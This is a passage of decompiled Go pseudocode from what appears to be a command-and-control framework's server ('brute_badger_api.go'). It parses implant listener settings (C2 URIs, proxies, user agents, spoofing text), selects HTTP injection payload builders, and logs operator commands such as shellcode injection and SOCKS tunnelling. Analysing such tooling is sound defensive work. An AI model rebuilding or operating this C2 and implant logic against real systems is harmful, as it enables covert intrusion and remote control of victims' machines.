  v438 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "empty_response", 14);
  if ( v438._1 != 0 )
  {
    if ( *(RTYPE **)v438._0 != &RTYPE_string )
      runtime.panicdottypeE(*(_QWORD *)v438._0, &RTYPE_string, &`RTYPE_interface {}`);
    v173 = *(__int64 **)(v438._0 + 8LL);
    v174 = *v173;
    v175 = v173[1];
    v384[18]._0 = v174;
    v384[18]._1 = v175;
  }
  v439 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "fallback", 8);
  if ( v439._1 == 0 )
    goto LABEL_348;
  if ( *(RTYPE **)v439._0 != &RTYPE_string )
    runtime.panicdottypeE(*(_QWORD *)v439._0, &RTYPE_string, &`RTYPE_interface {}`);
  v176 = *(__int64 **)(v439._0 + 8LL);
  v177 = *v176;
  v178 = v176[1];
  v179 = __sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( v179 != 0 )
  {
    v283 = v178;
    v339 = v177;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v179);
    LODWORD(v177) = v339;
    LODWORD(v178) = v283;
  }
  if ( (unsigned __int8)main.payload_arg_builder(
                          v177,
                          v178,
                          v391,
                          v393,
                          v395,
                          v397,
                          v399,
                          v274,
                          v402,
                          v364,
                          v319,
                          v318,
                          a13) != 0 )
  {
    if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    {
      v288 = v180;
      v289 = v182;
      v345 = v181;
      `sync.(*Mutex).lockSlow`(&stru_B898E8);
      v180 = v288;
      v181 = v345;
      v182 = v289;
    }
    v384[5] = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v181, v180, v182);
    v440 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "fallback_counter", 16);
    if ( v440._1 != 0 )
    {
      v183 = *(double **)(v440._0 + 8LL);
      if ( *(RTYPE **)v440._0 == &RTYPE_float64 )
        v184 = *v183;
      else
        v184 = 0.0;
      if ( *(RTYPE **)v440._0 == &RTYPE_float64 )
      {
        v383 = (__int64)v184;
      }
      else
      {
        if ( *(RTYPE **)v440._0 != &RTYPE_int )
          runtime.panicdottypeE(*(_QWORD *)v440._0, &RTYPE_int, &`RTYPE_interface {}`);
        v383 = *(_QWORD *)v183;
      }
    }
LABEL_348:
    v441 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "proxy", 5);
    if ( v441._1 != 0 )
    {
      if ( *(RTYPE **)v441._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v441._0, &RTYPE_string, &`RTYPE_interface {}`);
      v186 = *(_QWORD **)(v441._0 + 8LL);
      v187 = v186[1];
      v384[7]._0 = *v186;
      v384[7]._1 = v187;
      if ( strings.Index(5, v185, v186, "https") >= 0 )
        v384[7] = runtime.concatstring2(v324, "https=", 6, v384[7]._0, v384[7]._1);
    }
    v442 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "proxy_user", 10);
    if ( v442._1 != 0 )
    {
      if ( *(RTYPE **)v442._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v442._0, &RTYPE_string, &`RTYPE_interface {}`);
      v188 = *(__int64 **)(v442._0 + 8LL);
      v189 = *v188;
      v190 = v188[1];
      v384[8]._0 = v189;
      v384[8]._1 = v190;
    }
    v443 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "proxy_pass", 10);
    if ( v443._1 != 0 )
    {
      if ( *(RTYPE **)v443._0 != &RTYPE_string )
        runtime.panicdottypeE(*(_QWORD *)v443._0, &RTYPE_string, &`RTYPE_interface {}`);
      v191 = *(__int64 **)(v443._0 + 8LL);
      v192 = *v191;
      v193 = v191[1];
      v384[9]._0 = v192;
      v384[9]._1 = v193;
    }
    v444 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "die_offline", 11);
    if ( v444._1 != 0 )
    {
      if ( *(RTYPE **)v444._0 != &RTYPE_bool )
        runtime.panicdottypeE(*(_QWORD *)v444._0, &RTYPE_bool, &`RTYPE_interface {}`);
      if ( **(_BYTE **)(v444._0 + 8LL) != 0 )
        v384[1]._1 = 1;
    }
    v445 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, &unk_84C0FF, 3);
    if ( v445._1 != 0 )
    {
      if ( *(RTYPE **)v445._0 != &RTYPE_bool )
        runtime.panicdottypeE(*(_QWORD *)v445._0, &RTYPE_bool, &`RTYPE_interface {}`);
      if ( **(_BYTE **)(v445._0 + 8LL) != 0 )
        v384[2]._0 = 1;
    }
    v446 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "host", 4);
    if ( v446._1 != 0 && *(RTYPE **)v446._0 == &RTYPE_string )
    {
      v194 = *(_QWORD **)(v446._0 + 8LL);
      v195 = v194[1];
      v384[20]._0 = *v194;
      v384[20]._1 = v195;
    }
    v447 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "dnshost-lntdll", 7);
    if ( v447._1 != 0 && *(RTYPE **)v447._0 == &RTYPE_string )
    {
      v196 = *(_QWORD **)(v447._0 + 8LL);
      v197 = v196[1];
      v384[10]._0 = *v196;
      v384[10]._1 = v197;
    }
    v448 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "checkinA", 8);
    if ( v448._1 != 0 && *(RTYPE **)v448._0 == &RTYPE_string )
    {
      v198 = *(_QWORD **)(v448._0 + 8LL);
      v199 = v198[1];
      v384[11]._0 = *v198;
      v384[11]._1 = v199;
    }
    v449 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "idleA", 5);
    if ( v449._1 != 0 && *(RTYPE **)v449._0 == &RTYPE_string )
    {
      v200 = *(_QWORD **)(v449._0 + 8LL);
      v201 = v200[1];
      v384[12]._0 = *v200;
      v384[12]._1 = v201;
    }
    v450 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "spoofTxt", 8);
    if ( v450._1 != 0 && *(RTYPE **)v450._0 == &RTYPE_string )
    {
      v202 = *(_QWORD **)(v450._0 + 8LL);
      v203 = v202[1];
      v384[13]._0 = *v202;
      v384[13]._1 = v203;
    }
    v451 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "port", 4);
    if ( v451._1 != 0 && *(RTYPE **)v451._0 == &RTYPE_string )
      v384[4]._1 = strconv.Atoi(**(_QWORD **)(v451._0 + 8LL), *(_QWORD *)(*(_QWORD *)(v451._0 + 8LL) + 8LL));
    v452 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "useragent", 9);
    if ( v452._1 != 0 && *(RTYPE **)v452._0 == &RTYPE_string )
    {
      v204 = *(_QWORD **)(v452._0 + 8LL);
      v205 = v204[1];
      v384[21]._0 = *v204;
      v384[21]._1 = v205;
    }
    v453 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "c2_uri", 6);
    if ( v453._1 != 0 )
    {
      v466 = main.interface2slice(*(_QWORD *)v453._0, *(_QWORD *)(v453._0 + 8LL));
      v267 = v466._0;
      v268 = v466._1;
      v290 = v466._1;
      v346 = v466._0;
      v206 = 0;
      while ( v268 > v206 )
      {
        v236 = v206;
        v237 = 16 * v206;
        v238 = *(_QWORD *)(v237 + v267 + 8);
        v239 = *(_BYTE **)(v237 + v267);
        v240 = v238 != 0 && *v239 == 47;
        v319 = v236;
        if ( v240 )
          v384[24] = runtime.concatstring3(0, v384[24]._0, v384[24]._1, v239, v238, &unk_90EFE0, 1);
        else
          v384[24] = runtime.concatstring4(0, v384[24]._0, v384[24]._1, L"/", 1, v239, v238, &unk_90EFE0, 1);
        v206 = v319 + 1;
        v267 = v346;
        v268 = v290;
      }
      v241 = v384[24]._1;
      v242 = v384[24]._0;
      if ( v384[24]._1 != 0 )
      {
        v294 = v384[24]._1;
        v350 = v384[24]._0;
        v243 = runtime.memequal(v384[24]._0 + v384[24]._1 - 1LL, &unk_90EFE0, 1);
        v241 = v294;
        v242 = v350;
      }
      else
      {
        v243 = 0;
      }
      if ( (_BYTE)v243 != 0 )
      {
        v244 = v241 - 1;
        if ( v241 == 0 )
          runtime.panicSliceAlen(v243, v268, -1);
        v245 = v298 == 3;
      }
      else
      {
        v245 = v298 == 3;
        v244 = v241;
      }
      v384[24]._0 = v242;
      v384[24]._1 = v244;
      if ( v245 && *(_WORD *)v353 == 20292 && *(_BYTE *)(v353 + 2) == 72 && v402 == 1 )
        v384[24] = 0;
    }
    v457 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v341, "request_headers", 15);
    if ( v457._1 != 0 )
    {
      v246 = &`RTYPE_map[string]interface {}`;
      v250 = *(RTYPE **)v457._0 == &`RTYPE_map[string]interface {}` ? *(_QWORD *)(v457._0 + 8LL) : 0LL;
      if ( *(RTYPE **)v457._0 == &`RTYPE_map[string]interface {}` )
      {
        memset(v382, 0, sizeof(v382));
        runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v250, v382);
        while ( 1 )
        {
          v248 = v382[0];
          if ( v382[0] == 0 )
            break;
          if ( *(RTYPE **)v382[1] != &RTYPE_string )
            runtime.panicdottypeE(*(_QWORD *)v382[1], &RTYPE_string, &`RTYPE_interface {}`);
          runtime.concatstring3(
            v322,
            *(_QWORD *)v382[0],
            *(_QWORD *)(v382[0] + 8LL),
            &unk_84BFCD,
            2,
            **(_QWORD **)(v382[1] + 8LL),
            *(_QWORD *)(*(_QWORD *)(v382[1] + 8LL) + 8LL));
          v474 = runtime.stringtoslicebyte(v323);
          v458 = `encoding/base64.(*Encoding).EncodeToString`(qword_B59300, v474._0, v474._1, v474._2);
          v384[25] = runtime.concatstring3(0, v384[25]._0, v384[25]._1, v458._0, v458._1, &unk_90EFE0, 1);
          runtime.mapiternext(v382);
        }
        v253 = v384[25]._1;
        v246 = (RTYPE *)v384[25]._0;
        if ( v384[25]._1 != 0 )
        {
          v349 = (RTYPE *)v384[25]._0;
          v293 = v384[25]._1;
          v254 = runtime.memequal(v384[25]._0 + v384[25]._1 - 1LL, &unk_90EFE0, 1);
          v253 = v293;
          v246 = v349;
        }
        else
        {
          v254 = 0;
        }
        if ( (_BYTE)v254 != 0 )
        {
          v247 = v253 - 1;
          if ( v253 == 0 )
            runtime.panicSliceAlen(v254, v251, -1);
        }
        else
        {
          v247 = v253;
        }
        v384[25]._0 = v246;
        v384[25]._1 = v247;
      }
    }
    v473 = main.build_http_config(
             v395,
             v397,
             v399,
             v274,
             v252,
             (__int64)v246,
             v247,
             v248,
             v249,
             v383,
             v384[0]._0,
             v384[0]._1,
             v384[1]._0,
             v384[1]._1,
             v384[2]._0,
             v384[2]._1,
             v384[3]._0,
             v384[3]._1,
             v384[4]._0,
             v384[4]._1,
             v384[5]._0,
             v384[5]._1,
             v384[6]._0,
             v384[6]._1,
             v384[7]._0,
             v384[7]._1,
             v384[8]._0,
             v384[8]._1,
             v384[9]._0,
             v384[9]._1,
             v384[10]._0,
             v384[10]._1,
             v384[11]._0,
             v384[11]._1,
             v384[12]._0,
             v384[12]._1,
             v384[13]._0,
             v384[13]._1,
             v384[14]._0,
             v384[14]._1,
             v384[15]._0,
             v384[15]._1,
             v384[16]._0,
             v384[16]._1,
             v384[17]._0,
             v384[17]._1,
             v384[18]._0,
             v384[18]._1,
             v384[19]._0,
             v384[19]._1,
             v384[20]._0,
             v384[20]._1,
             v384[21]._0,
             v384[21]._1,
             v384[22]._0,
             v384[22]._1,
             v384[23]._0,
             v384[23]._1,
             v384[24]._0,
             v384[24]._1,
             v384[25]._0,
             v384[25]._1);
    v352 = (void *)v473._0;
    v296 = v473._1;
    v297 = v473._2;
    v410 = strconv.FormatInt(v384[4]._1, 10);
    v217 = runtime.concatstring5(
             0,
             (unsigned int)&unk_84BFCF,
             2,
             v384[20]._0,
             v384[20]._1,
             (unsigned int)&unk_90EFD8,
             1,
             v410._0,
             v410._1,
             (__int64)&unk_90EFE8,
             1);
    if ( a13 == 11 || a13 == 12 || a13 == 13 || a13 == 14 )
    {
      v219 = 15;
      v220 = "inject_http_min";
    }
    else
    {
      v219 = 11;
      v220 = "inject_http";
    }
    if ( a13 == 15 || a13 == 16 || a13 == 17 || a13 == 18 )
    {
      v219 = 15;
      v220 = "inject_http_net";
    }
LABEL_491:
    v222 = v296;
    v224 = v352;
    v225 = v219;
    v226 = v220;
    v221 = v297;
    v223 = v217;
    v118 = v273;
    goto LABEL_449;
  }
  v271 = 0;
  v369 = v181;
  *(_QWORD *)&v370 = v180;
  *((_QWORD *)&v370 + 1) = v182;
  v366 = 0;
  v365 = 0;
  *(_OWORD *)result._9 = 0;
  v276 = 0;
  result._9[2] = 0;
  *(_OWORD *)&result._9[3] = 0;
  *(_OWORD *)&result._9[5] = 0;
  result._9[7] = 0;
  result._9[8] = 0;
  *(_OWORD *)&result._9[9] = 0;
  *(_OWORD *)&result._9[11] = 0;
  *(_OWORD *)&result._9[13] = 0;
  if ( (v273 & 1) != 0 )
  {
    v275 = v273 & 0xFE;
    (*v385)();
  }
  result._8 = v276;
  result._0 = v271;
  result._1 = v369;
  result._4 = v366;
  result._7 = *((_QWORD *)&v365 + 1);
  result._6 = v365;
  result._2 = v370;
  result._5 = *((_QWORD *)&v366 + 1);
  result._3 = *((_QWORD *)&v370 + 1);
  return result;
}


/* ---- main.payload_arg_builder.func1  @ ./brute_badger_api.go:432  ---- */


/* ---- main.payload_arg_builder.func2  @ ./brute_badger_api.go:454  ---- */


/* ---- main.return_appended_args  @ ./brute_badger_api.go:692  ---- */
// main.return_appended_args
__int64 __golang main.return_appended_args(
        __int64 a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        __int64 a8)
{
  __int64 v8; // r14
  __int64 v9; // rsi
  __int64 v10; // rdx
  _UNKNOWN *retaddr; // [rsp+18h] [rbp+0h] BYREF
  __int64 v13; // [rsp+20h] [rbp+8h]
  __int64 v14; // [rsp+20h] [rbp+8h]
  __int64 v15; // [rsp+28h] [rbp+10h]
  __int64 v16; // [rsp+28h] [rbp+10h]
  __int64 v17; // [rsp+30h] [rbp+18h]
  __int64 v18; // [rsp+30h] [rbp+18h]
  __int64 v19; // [rsp+38h] [rbp+20h]
  __int64 v20; // [rsp+38h] [rbp+20h]
  __int64 v21; // [rsp+40h] [rbp+28h]
  __int64 v22; // [rsp+40h] [rbp+28h]
  __int64 v23; // [rsp+48h] [rbp+30h]
  __int64 v24; // [rsp+50h] [rbp+38h]
  __int64 v25; // [rsp+58h] [rbp+40h]
  _2__QWORDs v26; // 0:kr00_16.16
  _2__QWORDs v27; // 0:kr10_16.16
  _2__QWORDs v28; // 0:kr20_16.16

  while ( (unsigned __int64)&retaddr <= *(_QWORD *)(v8 + 16) )
  {
    v14 = a1;
    v16 = a2;
    v18 = a3;
    v20 = a4;
    v22 = a5;
    v23 = a6;
    v24 = a7;
    v25 = a8;
    runtime.morestack_noctxt();
    a1 = v14;
    a2 = v16;
    a3 = v18;
    a4 = v20;
    a5 = v22;
    a6 = v23;
    a7 = v24;
    a8 = v25;
  }
  v15 = a2;
  v13 = a1;
  v17 = a3;
  v19 = a4;
  v21 = a5;
  v26 = strings.Join(a6, a7, a8, &unk_910A68, 1);
  v27 = runtime.concatstring3(0, v13, v15, &unk_910A68, 1, v26._0, v26._1);
  v10 = v19;
  if ( v19 != 0 )
  {
    v28 = strings.Join(v17, v19, v21, &unk_910A68, 1);
    runtime.concatstring3(0, v27._0, v27._1, &unk_910A68, 1, v28._0, v28._1);
  }
  return strings.TrimRight(1, v9, v10, &unk_910A68);
}


/* ---- main.AddUserActivity  @ ./brute_badger_api.go:700  ---- */
// main.AddUserActivity
__int64 __golang main.AddUserActivity(
        _QWORD *a1,
        __int64 a2,
        __int64 a3,
        __int64 a4,
        __int64 a5,
        __int64 a6,
        __int64 a7,
        __int64 a8)
{
  __int64 v8; // r14
  _QWORD *v9; // rax
  __int64 v10; // rcx
  RTYPE *v11; // rdi
  _QWORD *v12; // rax
  __int64 *v13; // rdx
  _QWORD *v14; // rax
  __int64 *v15; // rdi
  __int64 v16; // r8
  __int64 v17; // rdi
  __int64 result; // rax
  __int64 v19; // rcx
  __int64 v20; // rbx
  __int64 v21; // rsi
  char v22; // bl
  char v23; // al
  char v24; // bl
  char v25; // al
  char v26; // bl
  char v27; // al
  char v28; // bl
  char v29; // al
  char v30; // bl
  bool v31; // bl
  _QWORD *v32; // rax
  __int64 v33; // rdx
  void **v34; // r11
  _QWORD *v35; // rax
  __int64 v36; // rdx
  void **v37; // r11
  _QWORD *v38; // rax
  __int64 v39; // rdx
  void **v40; // r11
  _QWORD *v41; // rax
  __int64 v42; // rdx
  void **v43; // r11
  _QWORD *v44; // rax
  __int64 v45; // rdx
  void **v46; // r11
  __int64 v47; // rbx
  char v49; // dl
  char v50; // al
  unsigned __int8 v51; // dl
  bool v52; // al
  _QWORD *v53; // rax
  __int64 v54; // r9
  void **v55; // r11
  char v56; // si
  char v57; // al
  __int64 v58; // rax
  __int64 v59; // rbx
  _QWORD *v60; // rax
  __int64 v61; // rdx
  void **v62; // r11
  _QWORD *v63; // rax
  __int64 v64; // rcx
  void **v65; // r11
  void *v66; // rdx
  void **v67; // r11
  int v68; // r8d
  int v69; // r10d
  int v70; // r11d
  __int64 v71; // rbx
  unsigned __int64 v72; // rcx
  __int64 v73; // rdx
  __int64 v74; // rax
  __int64 v75; // rbx
  _QWORD *v76; // rax
  void *v77; // rcx
  void **v78; // r11
  _QWORD *v79; // rax
  `interface {}` *v80; // rcx
  void **v81; // r11
  void **v82; // rax
  `interface {}` *v83; // rdx
  void **v84; // r11
  __int64 v85; // rcx
  void **v86; // r11
  __int64 v87; // rbx
  __int64 v88; // [rsp+10h] [rbp-1A8h]
  bool v89; // [rsp+6Fh] [rbp-149h]
  unsigned __int8 v90; // [rsp+6Fh] [rbp-149h]
  RTYPE *v91; // [rsp+88h] [rbp-130h]
  __int64 v92; // [rsp+90h] [rbp-128h] BYREF
  unsigned __int64 v93; // [rsp+98h] [rbp-120h]
  __int64 v94; // [rsp+A0h] [rbp-118h]
  __int64 v95; // [rsp+A8h] [rbp-110h]
  __int64 v96; // [rsp+B0h] [rbp-108h]
  __int64 v97; // [rsp+B8h] [rbp-100h]
  __int64 v98; // [rsp+C0h] [rbp-F8h]
  __int64 len; // [rsp+C8h] [rbp-F0h]
  __int64 v100; // [rsp+D0h] [rbp-E8h]
  _QWORD *v101; // [rsp+D8h] [rbp-E0h]
  _QWORD *v102; // [rsp+E0h] [rbp-D8h]
  __int64 v103; // [rsp+E8h] [rbp-D0h]
  void *v104; // [rsp+F0h] [rbp-C8h]
  __int64 v105; // [rsp+F8h] [rbp-C0h]
  __int64 v106; // [rsp+100h] [rbp-B8h]
  __int64 v107; // [rsp+108h] [rbp-B0h]
  __int64 v108; // [rsp+110h] [rbp-A8h]
  uint8 *str; // [rsp+118h] [rbp-A0h]
  __int64 v110; // [rsp+120h] [rbp-98h]
  `interface {}` *v111; // [rsp+128h] [rbp-90h]
  __int64 v112; // [rsp+130h] [rbp-88h]
  time.Time v113; // [rsp+138h] [rbp-80h]
  _QWORD v114[13]; // [rsp+150h] [rbp-68h] BYREF
  _QWORD *v115; // [rsp+1C0h] [rbp+8h]
  _QWORD *v116; // [rsp+1C0h] [rbp+8h]
  __int64 v117; // [rsp+1C8h] [rbp+10h]
  __int64 v118; // [rsp+1C8h] [rbp+10h]
  __int64 v119; // [rsp+1D0h] [rbp+18h]
  __int64 v120; // [rsp+1D0h] [rbp+18h]
  __int64 v121; // [rsp+1D8h] [rbp+20h]
  __int64 v122; // [rsp+1D8h] [rbp+20h]
  __int64 v123; // [rsp+1E0h] [rbp+28h]
  __int64 v124; // [rsp+1E0h] [rbp+28h]
  __int64 v125; // [rsp+1E8h] [rbp+30h]
  __int64 v126; // [rsp+1E8h] [rbp+30h]
  __int64 v127; // [rsp+1F0h] [rbp+38h]
  __int64 v128; // [rsp+1F0h] [rbp+38h]
  __int64 v129; // [rsp+1F8h] [rbp+40h]
  __int64 v130; // [rsp+1F8h] [rbp+40h]
  `[1]interface {}` *`p_[1]interface {}`; // 0:rax.8
  string v132; // 0:rdi.16
  string v133; // 0:kr20_16.16
  __QWORD__BYTE v134; // 0:kr30_16.16
  _2__QWORDs v135; // 0:krA0_16.16
  __QWORD__BYTE v136; // 0:krB0_16.16
  __QWORD__BYTE v137; // 0:kr160_16.16
  __QWORD__BYTE v138; // 0:kr170_16.16
  time.Time v139; // 0:kr00_24.24
  _3__QWORDs v140; // 0:kr68_24.24
  _3__QWORDs v141; // 0:kr80_24.24
  _3__QWORDs v142; // 0:krE8_24.24
  _3__QWORDs v143; // 0:kr100_24.24
  _3__QWORDs v144; // 0:kr128_24.24
  _3__QWORDs v145; // 0:kr140_24.24
  time.Time v146; // 0:rax.8,8:rbx.8,16:rcx.8

  while ( (unsigned __int64)&v92 <= *(_QWORD *)(v8 + 16) )
  {
    v116 = a1;
    v118 = a2;
    v120 = a3;
    v122 = a4;
    v124 = a5;
    v126 = a6;
    v128 = a7;
    v130 = a8;
    runtime.morestack_noctxt();
    a1 = v116;
    a2 = v118;
    a3 = v120;
    a4 = v122;
    a5 = v124;
    a6 = v126;
    a7 = v128;
    a8 = v130;
  }
  v125 = a6;
  v129 = a8;
  v127 = a7;
  v115 = a1;
  v123 = a5;
  v121 = a4;
  v119 = a3;
  v117 = a2;
  v139 = (time.Time)time.Now(a1);
  v113 = v139;
  if ( (v139.wall & 0x8000000000000000LL) != 0LL )
  {
    v113.ext = ((2 * v139.wall) >> 31) + 0xDD7B17F80LL;
    v113.wall = v113.wall & 0x3FFFFFFF;
  }
  v113.loc = nullptr;
  v146.wall = v113.wall;
  v146.ext = v113.ext;
  v146.loc = nullptr;
  v132.str = (uint8 *)"01-02-2006 15:04:05";
  v132.len = 19;
  v133 = time.Time.Format(v146, v132);
  str = v133.str;
  len = v133.len;
  if ( __sync_val_compare_and_swap((volatile signed __int32 *)&stru_B898E8, 0, 1) != 0 )
    `sync.(*Mutex).lockSlow`(&stru_B898E8);
  v134 = runtime.mapaccess2_faststr(&`RTYPE_map[string]int`, qword_B59000, v123, v125);
  if ( v134._1 != 0 )
  {
    v97 = *(_QWORD *)v134._0;
    v9 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]int`, qword_B59000, v123, v125);
    *v9 = v97 + 1;
  }
  else
  {
    *(_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]int`, qword_B59000, v123, v125) = 1;
  }
  memset(v114, 0, 96);
  runtime.mapiterinit(&`RTYPE_map[string]interface {}`, qword_B590B0, v114);
  while ( 1 )
  {
    if ( v114[0] == 0 )
    {
      result = 0;
      v19 = 0;
      v17 = 0;
      v16 = 0;
      goto LABEL_19;
    }
    v10 = *(_QWORD *)(v114[0] + 8LL);
    v11 = *(RTYPE **)v114[1];
    if ( v121 == v10 )
    {
      v103 = *(_QWORD *)(v114[1] + 8LL);
      v91 = v11;
      if ( (unsigned __int8)runtime.memequal(*(_QWORD *)v114[0], v119, v10) != 0 )
        break;
    }
    runtime.mapiternext(v114);
  }
  if ( v91 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(v91, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v12 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v103, "b_h_name", 8);
  if ( (RTYPE *)*v12 != &RTYPE_string )
    runtime.panicdottypeE(*v12, &RTYPE_string, &`RTYPE_interface {}`);
  v13 = (__int64 *)v12[1];
  v108 = *v13;
  v96 = v13[1];
  v14 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v103, "b_uid", 5);
  if ( (RTYPE *)*v14 != &RTYPE_string )
    runtime.panicdottypeE(*v14, &RTYPE_string, &`RTYPE_interface {}`);
  v15 = (__int64 *)v14[1];
  v16 = *v15;
  v17 = v15[1];
  result = v96;
  v19 = v108;
LABEL_19:
  v96 = result;
  v108 = v19;
  v95 = v17;
  v107 = v16;
  v20 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v20 != 0 )
  {
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v20);
    result = v96;
  }
  v21 = v117;
  if ( v117 >= 5 )
  {
    v23 = runtime.memequal(v115, "clear", 5);
    v21 = v117;
    v22 = v23;
    result = v96;
  }
  else
  {
    v22 = 0;
  }
  if ( v22 != 0 )
  {
    v24 = 1;
  }
  else if ( v21 >= 3 )
  {
    v25 = runtime.memequal(v115, &unk_84C102, 3);
    v21 = v117;
    v24 = v25;
    result = v96;
  }
  else
  {
    v24 = 0;
  }
  if ( v24 != 0 )
  {
    v26 = 1;
  }
  else if ( v21 >= 13 )
  {
    v27 = runtime.memequal(v115, "sockstcp_init", 13);
    v21 = v117;
    v26 = v27;
    result = v96;
  }
  else
  {
    v26 = 0;
  }
  if ( v26 != 0 )
  {
    v28 = 1;
  }
  else if ( v21 >= 14 )
  {
    v29 = runtime.memequal(v115, "sockettcp_send", 14);
    v21 = v117;
    v28 = v29;
    result = v96;
  }
  else
  {
    v28 = 0;
  }
  if ( v28 != 0 )
  {
    v31 = false;
  }
  else
  {
    if ( v21 >= 10 )
    {
      v30 = runtime.memequal(v115, "socks_stop", 10);
      result = v96;
    }
    else
    {
      v30 = 0;
    }
    v31 = v30 == 0;
  }
  if ( v31 )
  {
    v89 = v31;
    v106 = runtime.makemap_small(result);
    v112 = runtime.convTstring(str, len);
    v32 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v106, "time", 4);
    *v32 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v34 = runtime.gcWriteBarrier2();
      v33 = v112;
      *v34 = (void *)v112;
      v34[1] = (void *)v32[1];
    }
    else
    {
      v33 = v112;
    }
    v32[1] = v33;
    v112 = runtime.convTstring(v115, v117);
    v35 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v106, "full_cmd", 8);
    *v35 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v37 = runtime.gcWriteBarrier2();
      v36 = v112;
      *v37 = (void *)v112;
      v37[1] = (void *)v35[1];
    }
    else
    {
      v36 = v112;
    }
    v35[1] = v36;
    v112 = runtime.convTstring(v119, v121);
    v38 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v106, "badger", 6);
    *v38 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v40 = runtime.gcWriteBarrier2();
      v39 = v112;
      *v40 = (void *)v112;
      v40[1] = (void *)v38[1];
    }
    else
    {
      v39 = v112;
    }
    v38[1] = v39;
    v112 = runtime.convTstring(v108, v96);
    v41 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v106, "host", 4);
    *v41 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v43 = runtime.gcWriteBarrier2();
      v42 = v112;
      *v43 = (void *)v112;
      v43[1] = (void *)v41[1];
    }
    else
    {
      v42 = v112;
    }
    v41[1] = v42;
    v112 = runtime.convTstring(v107, v95);
    v44 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v106, "user", 4);
    *v44 = &RTYPE_string;
    if ( dword_B89DB0 != 0 )
    {
      v46 = runtime.gcWriteBarrier2();
      v45 = v112;
      *v46 = (void *)v112;
      v46[1] = (void *)v44[1];
    }
    else
    {
      v45 = v112;
    }
    v44[1] = v45;
    v47 = v117;
    result = (__int64)v115;
    if ( v117 >= 8 && *v115 == 0x74726F706D697370LL )
    {
      v49 = 1;
    }
    else if ( v117 >= 5 )
    {
      v50 = runtime.memequal(v115, "loadr", 5);
      v47 = v117;
      v49 = v50;
      result = (__int64)v115;
    }
    else
    {
      v49 = 0;
    }
    if ( v49 != 0 )
    {
      if ( (__int64)strings.genSplit(result, v47, &unk_910A68, 1, 0, -1)._1 >= 2 )
      {
        v140 = strings.genSplit(v115, v117, &unk_910A68, 1, 0, -1);
        v102 = (_QWORD *)v140._0;
        v141 = strings.genSplit(v115, v117, &unk_910A68, 1, 0, -1);
        if ( v140._1 == 0 )
          runtime.panicIndex(0, v141._1, 0);
        if ( v141._1 <= 1u )
          runtime.panicIndex(1, v141._1, v141._1);
        v135 = runtime.concatstring3(
                 0,
                 *v102,
                 v102[1],
                 &unk_910A68,
                 1,
                 *(_QWORD *)(v141._0 + 16LL),
                 *(_QWORD *)(v141._0 + 24LL));
        v112 = runtime.convTstring(v135._0, v135._1);
        v53 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, v106, "full_cmd", 8);
        *v53 = &RTYPE_string;
        if ( dword_B89DB0 != 0 )
        {
          v55 = runtime.gcWriteBarrier2();
          v54 = v112;
          *v55 = (void *)v112;
          v55[1] = (void *)v53[1];
        }
        else
        {
          v54 = v112;
        }
        v53[1] = v54;
        v52 = v89;
      }
      else
      {
        v52 = false;
      }
      v47 = v117;
      v51 = v52;
      result = (__int64)v115;
    }
    else
    {
      v51 = v89;
    }
    v90 = v51;
    if ( v47 >= 11 )
    {
      v57 = runtime.memequal(result, "shinject_ex", 11);
      v51 = v90;
      v47 = v117;
      v56 = v57;
      result = (__int64)v115;
    }
    else
    {
      v56 = 0;
    }
    if ( v56 != 0 )
    {
      if ( (__int64)strings.genSplit(result, v47, unk_90EFF0, 1, 0, -1)._1 >= 3 )
      {
        v142 = strings.genSplit(v115, v117, unk_90EFF0, 1, 0, -1);
        if ( v142._1 == 0 )
